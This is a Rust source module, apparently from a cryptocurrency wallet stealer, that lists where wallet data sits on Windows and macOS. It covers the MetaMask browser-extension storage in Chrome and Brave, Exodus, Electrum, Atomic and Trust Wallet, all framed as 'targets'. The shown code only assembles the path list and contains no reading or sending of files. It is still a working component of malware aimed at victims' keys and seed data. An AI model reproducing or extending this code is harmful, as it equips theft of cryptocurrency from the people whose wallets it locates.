use std::path::PathBuf;

#[derive(Debug, Clone)]
pub struct WalletTarget {
    pub name: String,
    pub paths: Vec<PathBuf>,
}

pub fn get_wallet_targets() -> Vec<WalletTarget> {
    if cfg!(target_os = "windows") {
        get_windows_targets()
    } else if cfg!(target_os = "macos") {
        get_macos_targets()
    } else {
        eprintln!("[!] Unsupported OS: {}", std::env::consts::OS);
        vec![]
    }
}

fn get_windows_targets() -> Vec<WalletTarget> {
    let local = dirs::data_local_dir().unwrap_or_else(|| PathBuf::from("."));
    let roaming = dirs::data_dir().unwrap_or_else(|| PathBuf::from("."));

    vec![
        WalletTarget {
            name: "metamask_chrome".into(),
            paths: vec![
                local.join(r"Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn"),
            ],
        },
        WalletTarget {
            name: "metamask_brave".into(),
            paths: vec![
                local.join(r"BraveSoftware\Brave-Browser\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn"),
            ],
        },
        WalletTarget {
            name: "exodus".into(),
            paths: vec![
                roaming.join(r"Exodus\exodus.wallet"),
            ],
        },
        WalletTarget {
            name: "electrum".into(),
            paths: vec![
                roaming.join(r"Electrum\wallets"),
            ],
        },
        WalletTarget {
            name: "atomic".into(),
            paths: vec![
                roaming.join(r"atomic\Local Storage"),
            ],
        },
        WalletTarget {
            name: "trust_wallet".into(),
            paths: vec![
                local.join(r"Trust Wallet"),
            ],
        },
    ]
}

fn get_macos_targets() -> Vec<WalletTarget> {
    let home = dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    let app_support = home.join("Library/Application Support");

    vec![
        WalletTarget {
            name: "metamask_chrome".into(),
            paths: vec![
                app_support.join("Google/Chrome/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn"),
            ],
        },
        WalletTarget {
            name: "metamask_brave".into(),
            paths: vec![
                app_support.join("BraveSoftware/Brave-Browser/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn"),
            ],
        },
        WalletTarget {
            name: "exodus".into(),
            paths: vec![
                app_support.join("Exodus/exodus.wallet"),
            ],
        },
        WalletTarget {
            name: "electrum".into(),
            paths: vec![
                home.join(".electrum/wallets"),
            ],
        },
        WalletTarget {
            name: "atomic".into(),
            paths: vec![
                app_support.join("atomic/Local Storage"),
            ],
        },
        WalletTarget {
            name: "trust_wallet".into(),
            paths: vec![
                app_support.join("Trust Wallet"),
            ],
        },
    ]
}